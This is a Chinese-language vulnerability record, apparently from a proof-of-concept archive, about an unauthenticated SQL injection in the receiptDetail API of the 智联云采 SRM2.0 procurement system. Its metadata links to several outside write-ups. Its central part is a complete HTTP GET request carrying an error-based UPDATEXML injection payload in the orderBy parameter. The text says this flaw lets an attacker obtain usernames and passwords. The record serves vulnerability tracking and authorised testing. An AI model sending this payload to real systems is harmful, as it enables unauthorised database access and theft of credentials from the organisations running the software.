---
title: 智联云采 SRM2.0 /adpweb/api/srm/delivery/receiptDetail SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 智联云采
published: '2024-11-29'
poc: Public
language: http
source: https://gobysec.net/updates#Zhilian
biupoc_url: https://poc.biu.life/ti/ODuHVz1reUctUTlZZAWhxfH3y2jODZr9KTcxUk5iYzbmpvgvouJ4CKUEya8Iur20992bTKEYR-tBJTAjMNX---llmsCjEHbZQfQzw743Or0Mc4kTaY6xA_B5WgbJ6TF7J0Rsh9Ut
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FreceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/mashiro_hibiki/article/details/144032790
- https://cn-sec.com/archives/3466534.html
- https://cn-sec.com/archives/3435437.html
- https://cn-sec.com/archives/3436436.html
- https://cn-sec.com/archives/3414630.html
- https://ddpoc.com/DVB-2024-8482.html
- https://blog.csdn.net/2303_77176437/article/details/143978513
- https://www.wlaqsys.com/archives/13142
---

# 智联云采 SRM2.0 /adpweb/api/srm/delivery/receiptDetail SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ODuHVz1reUctUTlZZAWhxfH3y2jODZr9KTcxUk5iYzbmpvgvouJ4CKUEya8Iur20992bTKEYR-tBJTAjMNX---llmsCjEHbZQfQzw743Or0Mc4kTaY6xA_B5WgbJ6TF7J0Rsh9Ut) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：智联云采
- **收录日期**：2024-11-29
- **PoC 状态**：Public

## 描述

智联云采 SRM2.0 是一款针对企业供应链采购管理难题及数字化转型需求的产品。该产品依托人工智能、物联网、大数据、云等前沿技术，帮助企业实现更具预测性的战略寻源、更具前瞻性的供应商管理和更具自动性的采购执行。该产品的 receiptDetail 接口存在 SQL 注入漏洞，未经身份认证的攻击者可获取用户名、密码等敏感信息。

## PoC

```http
GET /adpweb/api/srm/delivery/receiptDetail?orderBy=%28UPDATEXML%288058%2CCONCAT('1',CONCAT('euzmzzgonz',%20'-'),%20'wvgccfjtpe')%2C3521%29%29 HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Cookie: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.106 Safari/537.36
```

独立文件：[`pocs/2024/2024_智联云采-srm2-0-adpweb-api-srm-delivery-receiptdetail-sql-注入漏洞.http`](../../pocs/2024/2024_智联云采-srm2-0-adpweb-api-srm-delivery-receiptdetail-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Zhilian
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FreceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/mashiro_hibiki/article/details/144032790
- https://cn-sec.com/archives/3466534.html
- https://cn-sec.com/archives/3435437.html
- https://cn-sec.com/archives/3436436.html
- https://cn-sec.com/archives/3414630.html
- https://ddpoc.com/DVB-2024-8482.html
- https://blog.csdn.net/2303_77176437/article/details/143978513
- https://www.wlaqsys.com/archives/13142
